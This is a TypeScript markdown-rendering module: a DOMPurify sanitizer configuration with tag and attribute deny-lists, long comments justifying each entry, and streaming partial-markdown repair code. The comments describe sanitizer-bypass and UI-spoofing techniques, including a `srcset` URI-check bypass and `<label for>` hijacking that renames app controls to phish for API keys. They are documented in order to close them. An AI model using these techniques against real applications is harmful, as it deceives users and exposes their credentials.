 * `plaintext` and `xmp`, whose inner text the parser can re-read as markup — so
 * `KEEP_CONTENT` does not apply to them and the fallback goes too. Not just
 * text: `<audio>fallback <a href="…">download</a></audio>` renders as nothing
 * at all. Found by the surface×payload rows going red, not predicted.
 *
 * NOT OVERRIDDEN, and that is a decision rather than an oversight.
 * `FORBID_CONTENTS` is settable, and setting it would mean owning an upstream
 * security default in this file — precisely the trade the last paragraph of
 * this comment refuses. The cost is measured instead (zero bare-in-prose media
 * in either corpus), and what `<video>`'s children ARE by spec is a message
 * about a capability this app has decided not to have.
 *
 * `map`, `area` — THE IMAGE-MAP FOOTNOTE #612 LEFT, and checking it is what
 * turned it from a footnote into an entry: `<area href>` inside a `<map>`
 * applied to a rendered image really does take focus in Chromium 149. #612
 * called it "unreachable in practice" on the strength of the VIEWER chipping
 * every `<img>` — but the feed had no image pass then, so in a reply the image
 * rendered and its hot spots were live. (It has one since #1235; the update
 * notes and the approval preview still do not.) Both go, for the `option`/`optgroup`
 * reason again: `map` alone leaves orphaned `<area>`s. `usemap` on the `<img>`
 * itself survives and now points at a map that can never exist — a dangling
 * attribute with nothing on the other end, left rather than named in
 * `FORBID_ATTR` because taking it would buy nothing this line has not.
 *
 * `canvas` — THE WEAKEST ENTRY ON THIS LIST, said plainly. It is not focusable
 * and it cannot be drawn into: content cannot run script (`script-src 'self'`,
 * and DOMPurify refuses `on*` anyway), so a `<canvas>` in rendered markdown
 * renders NOTHING, ever. That is `<font>`'s argument from the sixth block — an
 * element kept only by the profile's inertia — with one addition: `width` and
 * `height` survive (they are in the layout set two paragraphs down), and a
 * `<canvas width="40" height="400">` measures 40×400 of empty box in Chromium
 * 149, so it was also a spacer a reply could push its own text down with.
 *
 * THAT SECOND ARGUMENT DOES NOT CLOSE THE NUISANCE and must not be read as
 * doing so: `<img width="1" height="4000">` survives this profile untouched and
 * lays out at that box even when it fails to load, and `img` stays for reasons
 * that outrank a spacer. What removing `canvas` closes is `canvas`. The entry
 * stands on the first argument — an element that can never render anything is
 * dead weight in an allow-list — and the second is a note, not a fix.
 *
 * `dialog` — NOT MEDIA, and it is here because #625 checked the sixth block's
 * claim that `rp` was the last UA-hidden tag in the profile and found it false.
 * `dialog:not([open])` is `display: none` in the UA sheet; verified in Chromium
 * 149, where a `<pre>` inside a closed `<dialog>` measures 0×0. That is
 * `datalist` exactly — a `<pre>` in the document, in the DOM, in a find, with a
 * working Copy button and no visible code — so it is fixed where it was found
 * rather than filed for later.
 *
 * WHAT NEEDED NO ENTRY, checked rather than assumed, because the obvious list to
 * write is the one in `stripMedia`: `iframe`, `embed`, `object`, `param` and
 * inline `<svg>` are NOT in DOMPurify's html profile at all and never survived
 * this function. Verified against the shipped 3.4.12 with this exact config.
 * Adding them would be a line that reads as protection and does nothing, and the
 * thing that would actually notice a profile change upstream is a test — so they
 * are pinned in `markdown.test.tsx` instead of named here.
 *
 * TWO CORPORA, because these tags have TWO input classes and the usual one
 * cannot speak for the viewer. Same method as #436 (`style`), #509 (aria/role),
 * #466/#598 (the presentational set) and #612 (the control tags):
 *
 *  - THE FEED's input is assistant prose. On this machine, 2026-08-20: 7,602
 *    captured transcripts, 18,639 assistant text blocks, 10.2 MB — `<audio` 5,
 *    `<video` 3, `<canvas` 1, `<map` 2, `<area` 3, `<iframe` 1, and ZERO for
 *    `<source`, `<track`, `<picture`, `<embed`, `<object`, `<param`, `<dialog`.
 *    Every one of the 15 was inside a code span, where `marked` escapes it to
 *    text and the sanitizer never sees an element. BARE IN PROSE: zero.
 *  - THE VIEWER's input is FILES, so the transcript corpus cannot price its
 *    chip. Scanned the markdown on this machine's project roots the same day:
 *    1,182 `.md` files, 15.4 MB — `<video` 2, `<audio` 3, `<source` 1,
 *    `<picture` 1, `<canvas` 7, `<map` 5, `<area` 1, `<iframe` 1, `<embed` 1,
 *    `<object` 1, `<track` 0, `<dialog` 0. Every one inside a fence or a span.
 *    BARE IN PROSE: zero — so the "media not shown" chip fires on NONE of the
 *    1,182 real documents, and what this costs the viewer is measured rather
 *    than argued. In the same scan `<img` had THREE bare-in-prose uses (a README
 *    centring screenshots by hand), which is the whole reason `img` stays.
 *
 * MARKDOWN EMITS NONE OF THEM. `marked` has no construct that produces a media,
 * embed or image-map element — `![alt](src)` is an `<img>` and that is the end
 * of the overlap — so unlike #612 this needed no renderer of its own. The GFM
 * surface is rendered in `markdown.test.tsx` and asserted against the whole
 * list, because #612's `input` is the lesson that this claim gets checked.
 *
 * `stripMedia` STAYS in the viewer, now unreachable from this pipeline. Same
 * status as `decoration-guard.ts`'s `style` line: belt-and-braces for HTML that
 * reaches a decoration pass from anywhere but here, not a second profile.
 *
 * The EIGHTH block is `label` (#654), and it is the shortest argument on this
 * list because every part of it has already been made: #612 closed CONTENT
 * DRAWING A CONTROL, and this closes CONTENT NAMING ONE OF OURS. One tag, one
 * mechanism, and the mechanism is the one thing on this page that reaches ACROSS
 * the boundary between rendered content and the app's own chrome.
 *
 * `<label for="…">` is not decoration and it is not scoped to its own subtree:
 * it binds to whatever element in THE WHOLE DOCUMENT carries that id, and it
 * then does two separate things to it. Both verified in Chromium 149, not
 * reasoned about:
 *
 *  - IT FORWARDS ACTIVATION, not merely focus. A click on the label focuses a
 *    text box, TOGGLES a checkbox, SELECTS a radio, and FIRES A BUTTON'S CLICK
 *    HANDLER. So a sentence in a reply becomes a click on one of the app's own
 *    controls — the #465 shape ("the DOM does not remember who wrote an
 *    element") with the forgery pointing the OTHER WAY: not content drawing
 *    something of ours, but content operating something of ours.
 *  - IT RENAMES THE CONTROL, and this half needs no click at all. Labels
 *    contribute the accessible name — ALL of them, concatenated in TREE ORDER.
 *    Measured on a fixture where the planted label came first: a field named
 *    "ntfy topic" was announced as "Paste your API key here to continue — ntfy
 *    topic", and a button named "Delete session" was renamed to "Save
 *    preferences" outright, with `role` forbidden and `ALLOW_ARIA_ATTR: false`
 *    already in force. That is #509's `aria-label` case exactly — "a lie the
 *    sighted reader cannot see" — arriving on a TAG after the attribute half
 *    was closed. It also passes straight through a modal: it survived both a
 *    `position:fixed` scrim and `aria-modal="true"`.
 *
 *    WHICH WORDS COME FIRST IS TREE ORDER, NOT "CONTENT WINS", and the first
 *    draft of this block had it backwards. `App.tsx` renders `SettingsDialog`,
 *    `UpdateDialog` and `CommandPalette` BEFORE
 *    `SessionGrid`, and nothing here is portalled (the renderer's only
 *    `createPortal` is `WorkspaceNoticeBanner`). So against the FEED and the
 *    VIEWER the app's own label is earlier and content's words are appended,
 *    not prepended. Appended is still a rename — "ntfy topic Paste your API key
 *    here to continue" is the same lie in the other order — but the sentence
 *    that says content comes first is false in this app, and this family has
 *    struck three of those already.
 *
 * WHAT BOUNDS THE CLICK HALF, said carefully because #612 and #625 both got
 * burned calling something unreachable — and the first draft of THIS paragraph
 * made the same mistake a third time. It claimed the only labelable elements
 * with ids were the two dialogs' fields, both behind a `position:fixed;inset:0`
 * scrim (true of those two: `elementFromPoint` over a planted label returns the
 * scrim, and a real click at those coordinates reaches nothing). IT IS NOT TRUE
 * OF THE APP. `SessionGrid`'s view tabs and `QuestionPanel`'s question tabs are
 * `<button role="tab" id={…}>` — labelable, id-bearing, and nowhere near a
 * scrim; the second set renders INSIDE THE FEED. So what actually bounds the
 * click half is not geometry: it is that those ids are `useId`-derived rather
 * than published, and the next paragraph but two says exactly how weak a bound
 * that is. The NAMING half was never bounded at all. A TAG LIST IS THE LAYER
 * THAT DEPENDS ON NEITHER — the same argument the `style` and media blocks
 * make, and the reason this is settled here rather than by auditing ids.
 *
 * `for` NEEDS NO ENTRY IN `FORBID_ATTR`, checked rather than assumed, because
 * the obvious next line is to add it. DOMPurify 3.4.12 keeps `for` on exactly
 * TWO elements — `<label>` and `<output>` — and strips it everywhere else
 * (`<p for="x">` comes back as `<p>`; verified with this exact config). One of
 * those two is now forbidden, and `<output for>` was measured to do NOTHING:
 * no click forwarding, no entry in `.labels`, no change to the target's
 * accessible name. Adding it would be a line that reads as protection and does
 * nothing — `iframe`/`embed`/`object`'s situation one block up — so it is
 * pinned by a test instead of named here. (`<output>` ITSELF is a separate
 * question this block does not answer: it maps to `role="status"`, an implicit
 * live region that survives `ALLOW_ARIA_ATTR: false` and `role` in
 * `FORBID_ATTR`. That is #509's harm on a tag, it is filed rather than fixed
 * here, and `for` is inert on it either way.)
 *
 * NOTHING LEGITIMATE IS LOST, and here the claim is easier than anywhere else on
 * this list: markdown has no construct that emits a `<label>`, and `<label>` has
 * no UA styling to lose. Chromium's UA sheet gives it `cursor: default` and
 * nothing more — same `display: inline`, same box, same type as a `<span>`
 * (measured: identical rects). `KEEP_CONTENT` keeps the words, so the ONLY
 * difference a reader can see is the mouse cursor over that run of text, which
 * goes back to being an ordinary text I-beam.
 *
 * Measured on both corpora, the way this family always measures (2026-08-21):
 *
 *  - THE FEED: 7,737 captured transcripts, 18,926 assistant text blocks,
 *    10.4 MB — `<label` 5, `for="…"` 3, `<output` 0. Every one inside a code
 *    span. BARE IN PROSE: zero.
 *  - THE VIEWER: 1,188 real `.md` files, 15.6 MB — `<label` 2, `for="…"` 1,
 *    `<output` 1. Every one inside a code span. BARE IN PROSE: zero.
 *
 * THE OTHER HALF IS NOT IN THIS FILE, and saying so here is the point of this
 * paragraph: forbidding the tag does not close `id`. `id` is an ordinary member
 * of the html profile and it stays — the viewer mints heading anchors through
 * it, and those slugs come from the DOCUMENT's own headings, so a document
 * already writes ids by an allowed route. Content can therefore still PLANT one
 * of the app's names.
 *
 * WHAT PLANTING ONE BUYS, and it is bounded by DIRECTION: every IDREF resolves
 * to the FIRST element in tree order carrying that id, so a forgery only
 * captures if it is EARLIER than the real element. Verified in Chromium 149
 * with the forgery placed first — the app's own `<label for>` then binds to
 * nothing (a `<span>` is not labelable, so the field loses its accessible name)
 * and `aria-activedescendant` resolves to the planted node, with no `role` on
 * it, because content cannot write one.
 *
 * IN THIS APP'S DOM there is exactly ONE such pairing today, and naming it is
 * the honest version of what the id work bought: `UpdateDialog` renders
 * GitHub's release notes and `App.tsx` renders it BEFORE `CommandPalette`, so
 * release-notes content really could capture the palette's `aria-controls` and
 * `aria-activedescendant`. Both dialogs, by contrast, render BEFORE the feed
 * and the viewer, so their fields were never capturable from those two surfaces
 * — their `useId` conversion is prophylaxis against a reorder, not a live fix,
 * and calling it more than that is how this family loses an absolute.
 *
 * AND `useId` ALONE IS NOT A SECRET. React 19 builds a client id as
 * `"_" + prefix + "r_" + n.toString(32) + "_"` from a MODULE-GLOBAL counter
 * that starts at zero (`react-dom` 19.2.7), so with an empty prefix — which is
 * what `main.tsx` passed until 2026-08-22 — the space a reply would have to
 * cover was a few hundred strings, not a secret. What `React.useId()` removes
 * is a STABLE, PUBLISHED name — `push-field-ntfy.topic` was the same string in
 * every build and every workspace, and it is written down in an issue.
 * **#673 (2026-08-22) closed the counter half:** `main.tsx` now passes a
 * per-launch crypto-random `identifierPrefix` (`lib/root-identity.ts`), so
 * every `useId`-derived id in the app carries 64 random bits minted at launch
 * and nothing written into a document or a reply beforehand can name one.
 * That is defence in depth, earned rather than asserted this time. THE CLOSURE
 * IS STILL THE TAG, which needs no name at all. All three halves are pinned by
 * tests (`root-identity.test.tsx` for the prefix).
 *
 * THE PURE LAYOUT ATTRIBUTES ARE STILL LEFT, and are weaker than any of the
 * above: `border`, `cellpadding`, `cellspacing`, `valign`, `nowrap`, `noshade`,
 * `clear`, `width` and `height` all survive. They size and space a box; none of
 * them hides content, repaints it, speaks to a screen reader, or takes focus,
 * which is where this file draws the line.
 *
 * Everything else is DOMPurify's default and deliberately so: its allow-list,
 * its `javascript:`-scheme refusal and its `on*`-attribute stripping are the
 * parts that get security review upstream, and re-deriving them here would mean
 * owning them here. What we choose is the PROFILE; what is safe inside it is
 * theirs.
 */
/**
 * DOMPurify's default URI rule (3.x `IS_ALLOWED_URI`, copied with its classes'
 * hyphens moved to the end, which is the same set), OR a `scheme://` address
 * whose scheme is not hard-denied. DOMPurify strips whitespace and controls
 * from the value before testing it, so `java script://` is judged as
 * `javascript://` and refused here. Case-insensitive like the default.
 */
export function appLinkAwareUriPattern(): RegExp {
  const DEFAULT_RULE = '^(?:(?:(?:f|ht)tps?|mailto|tel|callto|sms|cid|xmpp|matrix):|[^a-z]|[a-z+.-]+(?:[^a-z+.:-]|$))';
  return new RegExp(`${DEFAULT_RULE}|${appLinkHrefPattern()}`, 'i');
}

export const SANITIZE_CONFIG: SanitizeConfig = {
  USE_PROFILES: { html: true },
  // Everything after `style` rides here rather than in a flag because no flag
  // covers any of it: `role` and the legacy presentational set and `tabindex`
  // are all ordinary members of the html profile's allow-list, and
  // `ALLOW_ARIA_ATTR` governs only the `aria-*` pattern. `FORBID_ATTR` is
  // checked FIRST in DOMPurify 3.4.12 (`_isValidAttribute`), ahead of both the
  // allow-list and the aria branch, so this wins wherever the two could
  // disagree — verified against the shipped source, not assumed.
  //
  // `align` is the deliberate omission: `marked` writes it for GFM table
  // alignment, so it is the one member of the legacy set that markdown itself
  // emits. See the comment above, and the test that pins it.
  FORBID_ATTR: [
    'style',
    'role',
    'color',
    'bgcolor',
    'background',
    'face',
    'size',
    'hidden',
    'popover',
    'popovertarget',
    'popovertargetaction',
    'inert',
    'tabindex',
    // #1080. `img-src` gained the one scheme a document picture rides on, and
    // the feed and the update dialog put this output in a live `<img>` with no
    // image pass of their own. DOMPurify's URI check reads only the START of a
    // value and `srcset` is a LIST — `srcset=",sb-doc-image://…"` survived it,
    // measured on the shipped sanitizer. Markdown writes neither attribute, so
    // both go, and `src` (one URL, checked whole) is the only source an image
    // can name.
    'srcset',
    'sizes',
  ],
  // The tag half (#612, extended by #625 and #654). Same shape as `FORBID_ATTR`
  // and for the same reason: every one of these is an ordinary member of the html
  // profile's TAG allow-list, so no flag reaches them and each has to be named.
  // `KEEP_CONTENT` is left at its default `true`, which is the half that makes
  // this safe to do at all — the element goes, its children stay. TWO
  // EXCEPTIONS, and they are DOMPurify's, not ours: `audio` and `video` are in
  // its default `FORBID_CONTENTS`, so those two take their fallback with them.
  // See the seventh block above for why that is accepted rather than overridden.
  //
  // `input` is the one markdown emits, and it is only safe to name here
  // because `MARKED_OPTIONS`' renderer draws the task-list checkbox as a glyph
  // before this runs. Delete that renderer and this line starts eating
  // checklists — see the comment above, and the test that pins it.
  //
  // NOT HERE, and deliberately: `img` (markdown's own, for every `![alt](src)`),
  // and `iframe` / `embed` / `object` / `param`, which are not in the profile at
  // all — see the seventh block above, and the test that pins the difference.
  FORBID_TAGS: [
    // #612 — controls, legacy presentation, and the UA-hidden tags
    'button',
    'input',
    'select',
    'option',
    'optgroup',
    'datalist',
    'textarea',
    'center',
    'marquee',
    'font',
    'rp',
    // #625 — media and its children, the image map, the empty box, and the
    // second UA-hidden tag `rp` claimed to be the last of
    'audio',
    'video',
    'source',
    'track',
    'picture',
    'map',
    'area',
    'canvas',
    'dialog',
    // #654 — the tag that NAMES a control instead of drawing one
    'label',
  ],
  ALLOW_DATA_ATTR: false,
  ALLOW_ARIA_ATTR: false,
  // #1658: which link addresses survive. DOMPurify's own default rule, plus
  // ONE addition: a `scheme://` address whose scheme is not on the hard-deny
  // list (`shared/app-links.ts`), so a `vscode://…` or `obsidian://…` link in
  // a reply keeps its `href` and can be asked about on click. Without this the
  // sanitizer dropped the href and the link was dead before any handler ran.
  // A survivor is NOT an opened link: the feed asks first and main re-checks;
  // the viewer and the update dialog refuse every scheme but their own.
  ALLOWED_URI_REGEXP: appLinkAwareUriPattern(),
};

// FROZEN, because "one configuration" is this module's entire thesis and an
// exported mutable object is a second one waiting to be written at runtime:
// `SANITIZE_CONFIG.FORBID_ATTR.pop()` from anywhere in the renderer would
// re-open the hole for every surface at once, silently, with the source still
// reading exactly as it does here. BOTH nested arrays and the profile object
// are frozen too — freezing only the top level leaves them mutable, which is
// where the policy actually lives.
//
// Frozen as statements rather than by wrapping the literal in `Object.freeze`
// so the declared type stays `SanitizeConfig`: DOMPurify's `FORBID_ATTR` and
// `FORBID_TAGS` are `string[]`, and a frozen literal infers `readonly string[]`,
// which would need a cast to assign. Runtime immutability, no cast.
Object.freeze(SANITIZE_CONFIG);
Object.freeze(SANITIZE_CONFIG.FORBID_ATTR);
Object.freeze(SANITIZE_CONFIG.FORBID_TAGS);
Object.freeze(SANITIZE_CONFIG.USE_PROFILES);

/**
 * Markdown in, sanitized HTML out. The only place either library is called.
 *
 * Exported as a function as well as a component because the viewer needs the
 * HTML in its own container with its own scroll handling, and "render markdown
 * without mounting `<Markdown>`" must not be a reason to write a second
 * pipeline.
 */
export function renderMarkdown(text: string): string {
  return DOMPurify.sanitize(marked.parse(text, MARKED_OPTIONS), SANITIZE_CONFIG);
}

/**
 * How many repair rounds `completePartialMarkdown` will run (#635).
 *
 * Repairs compose — `**bold and `code` needs a backtick AND a `**`, and each
 * round can only see the construct the lexer stopped on. Three is the reference
 * implementation's number (see below) and it is a fixpoint bound, not a budget:
 * the loop exits the moment a round finds nothing, which is the common case
 * after one.
 */
const PARTIAL_ROUNDS = 3;

/**
 * The placeholder URL for a half-typed link, and it is a DELIBERATE DIVERGENCE
 * from the reference implementation, which uses `https://microsoft.com` (#635).
 *
 * `[docs](htt` has to become SOMETHING for the line to render as a link instead
 * of as literal brackets, and whatever we choose is briefly a real `<a href>` in
 * a real conversation. An invented external origin is a URL the session never
 * said, sitting in the feed under the user's cursor for one frame — and
 * `markdown-links.ts` would answer a click on it by asking the OS to open it.
 * `#` is the one href that cannot navigate anywhere: it is same-document by
 * definition, it survives the sanitizer, and it is replaced the instant the real
 * URL finishes arriving.
 */
const PARTIAL_LINK_HREF = '#';

/**
 * The trailing inline construct a paragraph is in the middle of writing, as the
 * text that would close it — or `undefined` if it is not mid-construct.
 *
 * Walks the paragraph's inline tokens from the END backwards, because that is
 * where the stream is: an earlier `**` that already closed is not our business,
 * and only a `text` token can hold an unclosed marker (an emphasis that PARSED
 * is by definition complete). The last LINE of the token is what is examined
 * rather than the whole of it, so a `_` three paragraphs up cannot claim a
 * repair that belongs to the word being typed now.
 *
 * THE ORDER OF THE TESTS IS NO LONGER LOAD-BEARING, and this comment used to
 * say it was. With the reference implementation's loose tests it genuinely was
 * — `/\*\w/` matched the second asterisk of `**wor`, so asking it before `**`
 * closed a two-character marker with one character and the emphasis never
 * resolved. The anchored versions below cannot: `\*\w` requires a word
 * character immediately after a SINGLE asterisk, which `**wor` does not have.
 * The order is kept anyway — it costs nothing, it matches the reference, and it
 * is the correct order if any of these is ever loosened again.
 */
function trailingInlineFix(token: Tokens.Paragraph | Tokens.Text): string | undefined {
  const inline = token.tokens;
  if (!inline) return undefined;
  for (let i = inline.length - 1; i >= 0; i--) {
    const t = inline[i];
    // Only raw text can be mid-construct — see the header.
    if (t.type !== 'text') continue;
    const lines = t.raw.split('\n');
    const line = lines[lines.length - 1];
    // EVERY ONE OF THESE REQUIRES THE CONSTRUCT TO LOOK OPEN, and the first
    // version of this function did not — it asked `line.includes('`')` and
    // `line.includes('**')` and `/\*\w/`, which fire on ordinary prose. Review
    // caught it and it was reproduced before being fixed; these were the actual
    // outputs, and the `](#)` one cascades because `PARTIAL_ROUNDS` runs the
    // mis-fire three times:
    //
    //   'see the note [1] below'      → 'see the note [1] below](#)))'
    //   'in Python 2 ** 8 is 256'     → 'in Python 2 ** 8 is 256******'
    //   'glob **/*.ts matches'        → '<strong>/*.ts matches</strong>'
    //   'the cost is 4*5 dollars'     → 'the cost is 4<em>5 dollars</em>'
    //
    // An agent writing `[1]`, `[options]`, `2 ** 8` or `**/*.ts` is not an
    // exotic input, and the junk stayed on screen for the rest of the
    // paragraph. `markdown.test.tsx` now runs a table of ordinary prose through
    // this and asserts it comes back UNCHANGED — the guard that was missing,
    // because every case in the original table was a constructed partial.
    //
    // What stays deliberately ambiguous: a backtick or `_` run into a word
    // (`a `backtick`, `_private`) really is indistinguishable from the start of
    // a code span or emphasis, and closing it is the better guess while text is
    // arriving.
    if (/`[^`\s]/.test(line)) return '`';
    if (/\*\*\w/.test(line)) return '**';
    if (/(^|[\s([{])\*\w[^*]*$/.test(line)) return '*';
    if (/(^|[\s([{])__\w[^_]*$/.test(line)) return '__';
    if (/(^|[\s([{])_\w[^_]*$/.test(line)) return '_';
    // A link, in its three half-written shapes. `[text](url` and `[text](` are
    // one case; the destination having started a TITLE (`[t](u "ti`) is the
    // second, and needs the quote closed before the paren; a bare `[text` has
    // no destination at all yet and needs the whole tail.
    // `[^)]*$` is what stops the cascade: once a round has appended `](#)`, the
    // line ENDS in `)` and this no longer matches, so round two does not append
    // another one. The original `\(\w*` matched a destination that was already
    // closed, three times over.
    const openDest = /(^|\s)\[[^\]]*\]\([^)]*$/.test(line);
    const danglingDest = /^[^[]*\]\([^)]*$/.test(line);
    if (
      openDest ||
      (danglingDest && inline.slice(0, i).some((p) => p.type === 'text' && /\[[^\]]*$/.test(p.raw)))
    ) {
      const after = inline.slice(i + 1);
      const titleInNext =
        after[0]?.type === 'link' && after[1]?.type === 'text' && /^ *"[^"]*$/.test(after[1].raw);
      return titleInNext || /^[^"]* +"[^"]*$/.test(line) ? '")' : ')';
    }
    // An OPEN bracket — no `]` anywhere after it. `\[\w*` matched a closed
    // `[1]` because `\w*` is happy with zero characters.
    if (/(^|\s)\[[^\]]*$/.test(line)) return `](${PARTIAL_LINK_HREF})`;
  }
  return undefined;
}

/**
 * A GFM table that has a header row and no separator row yet, repaired.
 *
 * This is the ONE repair that is not a suffix, and that is why it is shaped
 * differently from every other one here: a table needs its `| --- |` line to be
 * a table at all, and that line goes BETWEEN the header and whatever has been
 * typed of the first body row. So the tail is rewritten rather than appended to,
 * and a half-typed body row is DROPPED — it reappears one delta later as a real
 * row, which is a cell arriving late rather than a table flickering in and out
 * of being a paragraph.
 *
 * Returns the replacement for `raw`, or `undefined` if this is not a table
 * being born — the guards matter more than the repair, because `|` is an
 * ordinary character in prose and a false positive would rewrite a sentence.
 */
function tableFix(raw: string): string | undefined {
  const lines = raw.split('\n');
  let columns: number | undefined;
  let partialRow = false;
  for (let i = 0; i < lines.length; i++) {
    const line = lines[i].trim();
    if (columns === undefined) {
      // The header: count its cells. Anything before a `|` line is not ours.
      if (!/^\s*\|/.test(line)) return undefined;
      // COUNT THE SEPARATORS, NOT THE FILLED CELLS. Matching `\|[^|]+` needs at
      // least one character per cell, so `| a || b |` counted 2 columns instead
      // of 3 and the generated separator row did not match the header — the
      // table silently stayed a paragraph (review). Splitting counts the empty
      // one: a row with a leading and a trailing pipe yields two empty edge
      // pieces, so the cells are everything between them.
      const pieces = line.split('|');
      columns = pieces.length - (/\|\s*$/.test(line) ? 2 : 1);
    } else if (/^\s*\|/.test(line)) {
      // A second `|` line that is NOT the last one means the text moved on past
      // this table without ever separating it — not a table being born.
      if (i !== lines.length - 1) return undefined;
      partialRow = true;
    } else {
      return undefined;
    }
  }
  if (columns === undefined || columns < 1) return undefined;
  const head = partialRow ? lines.slice(0, -1).join('\n') : raw;
  return `${head}${/\|\s*$/.test(head) ? '' : '|'}\n|${' --- |'.repeat(columns)}`;
}

/**
 * Markdown that is still being written, completed just enough to parse as what
 * it is becoming (#635).
 *
 * TEXT IN, TEXT OUT, and that is the whole security design rather than a
 * stylistic choice. The alternative — and it is what the reference
 * implementation does — is to patch `marked`'s TOKEN list and hand it to
 * `marked.parser()`, which is a second entry point into the library and
 * therefore a second thing that has to be kept in step with `MARKED_OPTIONS`
 * and with the sanitizer. Returning a STRING means the partial render is
 * `renderMarkdown()` — the same `marked.parse` → `DOMPurify.sanitize` call, in
 * the same order, with the same frozen configuration — and the surface's
 * `decorate` pass still runs after it. The #410/#465 guard ordering holds by
 * CONSTRUCTION here, not by a reviewer noticing. There is exactly one pipeline,
 * which is the thesis this file exists to defend.
 *
 * WHAT IT COSTS is precision: re-lexing the completed string is a little
 * cruder than patching tokens in place, and it costs one extra lex per round.
 * Measured against the corpus (see the component below) the whole pipeline is
 * 0.07 ms on a median block, so the trade is paid in microseconds.
 *
 * WHAT DOES NOT NEED REPAIRING, measured against the shipped `marked` 18.0.7
 * with `MARKED_OPTIONS` rather than assumed — this list is the reason the
 * function is as small as it is:
 *
 *  - AN UNCLOSED CODE FENCE. ```` ```js\nconst a = 1; ```` renders a correct
 *    `<pre><code class="language-js">`: the fence tokenizer terminates at end of
 *    input. The received wisdom is that an open fence "swallows everything after
 *    it", and while streaming there IS nothing after it — the open fence is the
 *    end of the document by definition. Auto-closing fences was the first thing
 *    #635 proposed and it would have been code that did nothing.
 *  - A PARTIAL HEADING (`## Head`), A PARTIAL LIST (`- one\n- tw`), and a table
 *    that already HAS its separator row. All three are block constructs that
 *    parse from their opening marker, so they are already what they will be.
 *
 * What is left is the inline set — emphasis, code spans and links, which need a
 * CLOSING marker to exist at all — and the table before its separator arrives.
 * That is the same set the reference implementation covers, arrived at from the
 * other direction.
 *
 * WHERE IT LOOKS, said precisely because the sentence above overclaimed until
 * review checked it: the inline repair reaches a trailing PARAGRAPH and the
 * last item of a trailing TIGHT LIST, and nothing else. A heading, a blockquote
 * or a loose list item that is mid-emphasis still shows its raw `**` until it
 * closes — `'## Head with **bol'`, `'> quoted **bol'` and
 * `'- a\n\n  para **bol'` are all deliberate no-ops. That is a scope decision
 * rather than an oversight: in those constructs a stray marker is one short
 * line rather than a whole paragraph, and every extra case is another chance to
 * repair prose that did not need it — which `trailingInlineFix` already shipped
 * a bug of exactly that kind.
 */
export function completePartialMarkdown(text: string): string {
  let out = text;
  for (let round = 0; round < PARTIAL_ROUNDS; round++) {
    const repaired = repairOnce(out);
    if (repaired === undefined) break;
    out = repaired;
  }
  return out;
}

/**
 * One repair round: the completed text, or `undefined` if nothing is open.
 *
 * NEWLINES ARE NORMALISED FIRST, and that is a correctness fix rather than
 * tidiness (found in review). `marked` collapses `\r\n` and `\r` to `\n` before
 * it lexes, so `token.raw` sums to the NORMALISED length while `text.slice()`
 * would index the ORIGINAL — every CRLF before a token shifts `offset` one to
 * the left, and the table repair then slices from the wrong place. On a
 * Windows-first app whose streamed text carries quoted files and tool output,
 * CRLF is not a hypothetical. Lex and slice the same string and the drift
 * cannot exist.
 *
 * It does not cost the no-op property that the end-of-turn flip depends on: a
 * round with nothing to repair still returns `undefined`, so a document with no
 * open construct is returned byte-for-byte as it arrived, CRLF included.
 */
function repairOnce(original: string): string | undefined {
  const text = original.includes('\r') ? original.replace(/\r\n|\r/g, '\n') : original;
  // `lexer` rather than `parse` so the repair can see WHICH construct the text
  // ended inside. It is the same library under the same options; nothing here
  // renders, and the repaired string goes back through `renderMarkdown`.
  //
  // A SHALLOW COPY, AND IT IS NOT OPTIONAL — this is the one place in the file
  // where `Object.freeze(MARKED_OPTIONS)` bites. The freeze comment above says
  // it is safe "because `marked` copies options into a fresh object per parse
  // rather than writing to ours", and that is true of `marked.parse` and FALSE
  // of `marked.lexer`: `new Lexer(options)` assigns `options.tokenizer` onto the
  // object it was handed, so passing the frozen constant throws
  // `Cannot add property tokenizer, object is not extensible` on the first
  // streamed token. Found by the suite, not by reading. Spread rather than a
  // hand-written subset so the lexer keeps taking its settings FROM the one
  // constant — `gfm` decides whether a table is a table, and a second copy of
  // that answer is the drift this whole file exists to prevent.
  const tokens = marked.lexer(text, { ...MARKED_OPTIONS });
  let offset = 0;
  for (let i = 0; i < tokens.length; i++) {
    const token = tokens[i];
    const last = i === tokens.length - 1;
    // A table being born: `marked` reads a header row with no separator as an
    // ordinary paragraph, so this is the shape to look for. Checked on EVERY
    // token rather than only the last because the header and the first body row
    // can arrive as one paragraph with prose already after them.
    if (token.type === 'paragraph' && /(\n|^)\|/.test(token.raw)) {
      const fixed = tableFix(text.slice(offset));
      return fixed === undefined ? undefined : text.slice(0, offset) + fixed;
    }
    // Everything else is a SUFFIX on the end of the document, and it is only
    // ever the last token that can be mid-write. A list's incomplete inline
    // lives in its final item, which is also the end of the text, so appending
    // reaches it without reconstructing the list.
    if (last && (token.type === 'paragraph' || token.type === 'list')) {
      const paragraph =
        token.type === 'paragraph'
          ? (token as Tokens.Paragraph)
          : lastParagraphOfList(token as Tokens.List);
      const suffix = paragraph === undefined ? undefined : trailingInlineFix(paragraph);
      return suffix === undefined ? undefined : text + suffix;
    }
    offset += token.raw.length;
  }
  return undefined;
}

/**
 * The final list item's trailing text, if it is a plain one.
 *
 * `inRawBlock` is the reference implementation's own guard and it is kept: an
 * item whose tokens came out of raw HTML is not prose being typed, and
 * appending a `**` to it would be writing into markup the sanitizer is about to
 * judge.
 */
function lastParagraphOfList(list: Tokens.List): Tokens.Text | undefined {
  const item = list.items[list.items.length - 1];
  if (!item || 'inRawBlock' in item) return undefined;
  const tail = item.tokens?.[item.tokens.length - 1];
  return tail?.type === 'text' ? (tail as Tokens.Text) : undefined;
}

/**
 * The attribute that says "this block is still filling in".
 *
 * It is a `data-` attribute rather than a class, and that is the forgery
 * argument rather than a preference (#635). The caret is drawn from CSS off
 * this attribute, so anything wearing it gets one — and a reply that could
 * write it onto itself would be painting a "still typing" cue onto a turn that
 * finished, in every surface at once. `SANITIZE_CONFIG` sets
 * `ALLOW_DATA_ATTR: false`, so no `data-*` survives from CONTENT anywhere, with
 * or without a decoration pass; React writes this one onto the container, which
 * is markup content never reaches. A `class` would have needed the feed's
 * take-back pass to be safe, and `UpdateDialog` renders `.feed-md` with no
 * decoration pass at all.
 */
export const STREAMING_ATTR = 'data-feed-streaming';

/**
 * How long a coalescing window is, as a promise rather than a number: ONE
 * ANIMATION FRAME. `requestAnimationFrame` is the unit because the thing being
 * saved is a paint, and deltas arrive on the CLI's schedule rather than the
 * compositor's — a burst of forty tokens inside one tick has to become one
 * render, not forty.
 */
function useCoalesced(text: string, streaming: boolean | undefined): string {
